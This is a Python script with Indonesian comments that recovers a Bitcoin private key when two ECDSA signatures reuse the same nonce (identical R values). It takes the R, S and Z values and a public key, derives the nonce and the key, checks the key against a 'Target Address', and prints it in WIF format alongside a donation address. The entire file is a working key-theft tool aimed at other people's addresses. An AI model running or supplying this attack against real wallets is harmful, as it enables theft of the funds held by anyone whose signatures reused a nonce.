#Printing Title
print("[+] Get Private Key From RSZ")


#Importing Modules
from bitcoin import *
from sys import exit as metu
from time import sleep as turu
turu(5)
print("[+] Enjoy ... !")
turu(5)
print("[+] Buy Me Some Coffe\n  Doge: DPwapySUcyFWoRmwek3nT6VAqWcvB8LgbQ")
turu(5)
print("[+] Program Dimulai ...")
turu(3)

## Membuat Variable RSZ dari User Input
R1 = input("Masukan Value R1: \n")
S1 = input("Masukan Value S1: \n")
Z1 = input("Masukan Value Z1: \n")
R2 = input("Masukan Value R2: \n")
S2 = input("Masukan Value S2: \n")
Z2 = input("Masukan Value Z2: \n")
pub = input("Masukan Value Public Key: \n")

## Chek Nilai R1 dan R2 sama atau tidak, Kalau sama Private Key Bisa di Kalkulasi, Kalau tidak , maka Private Key tidak Bisa di Kalkulasi

if R1 != R2:
    print("[!] Sorry, R1 dan R2 Tidak Sama, Private Key Tidak Bisa di Kalkulasi")
    metu(1)
# Jika Nilai R1 sama dengan R2 Maka Private Key Bisa di Kalkulasi.
else:
    #Conversikan Value RSZ ke dalam Integer(Desimal), dan pubkey ke address Target.
    r,s1,z1,s2,z2 = hash_to_int(R1), hash_to_int(S1), hash_to_int(Z1), hash_to_int(S2), hash_to_int(Z2)
    print("[+] Data RSZ sudah siap Untuk Perhitungan")
    #Untuk Mengkonversi Hash ke Integer Saya menggunakan Fungsi Hash_to_int , fungsi yang ada dalam modul Bitcoin.
    turu(1)
    #Cari Format Pubkey Untuk menentukan type Target Address (Compressed / Uncompressed)
    format_pubkey = get_pubkey_format(pub)
    address_format = "compressed" if format_pubkey == "hex_compressed" else "uncompressed"
    print(f"[+] Format Address: {address_format}")
    target_address = pubtoaddr(pub)
    print(f"[+] Target Address: {target_address}")

    #Membuat List RSZ, untuk Mencari Kandidat Nilai K
    rsz = [[r,s1,z1,s2,z2],[r,-s1,z1,s2,z2],[r,s1,z1,-s2,z2],[r,-s1,z1,-s2,z2]]
    #Sekarang Cari Nilai K dari List RSZ
    for nonce in rsz:
        r,s,z,ss,zz = nonce
        #Nilai K bisa dicari dengan Persamaan 
        # k = mod_inversi(s-ss) * (z - zz) mod N
        k = inv(s-ss, N) * (z - zz) % N
        #Jika Nilai K sudah di Kalkulasi maka kita cari Titik Curve Point K 
        xk, yk = fast_multiply(G, k)
        #chek nilai xk sama atau tidak dengan nilai r, jika sama, maka private key bisa di kalkulasi
        if xk == r:
            print("[+] Nilai K ditemukan, Privat Key Bisa di Hitung.")
            turu(3)
            print("[+] Menghitung Nilai Private Key")
            turu(3)
            priv = inv(r, N) * (k * s - z) % N
            wif_format = "wif_compressed" if format_pubkey == "hex_compressed" else "wif"
            priv_wif = encode_privkey(priv, wif_format)
            ## Chek Privkey Apakah Cocok dengan Target Address
            if privtoaddr(priv_wif) == target_address:
                print(f"[+] Private Key Ketemu: {priv_wif}\n    Address: {target_address}")
                print("[+] Program Selesai ..")
            break
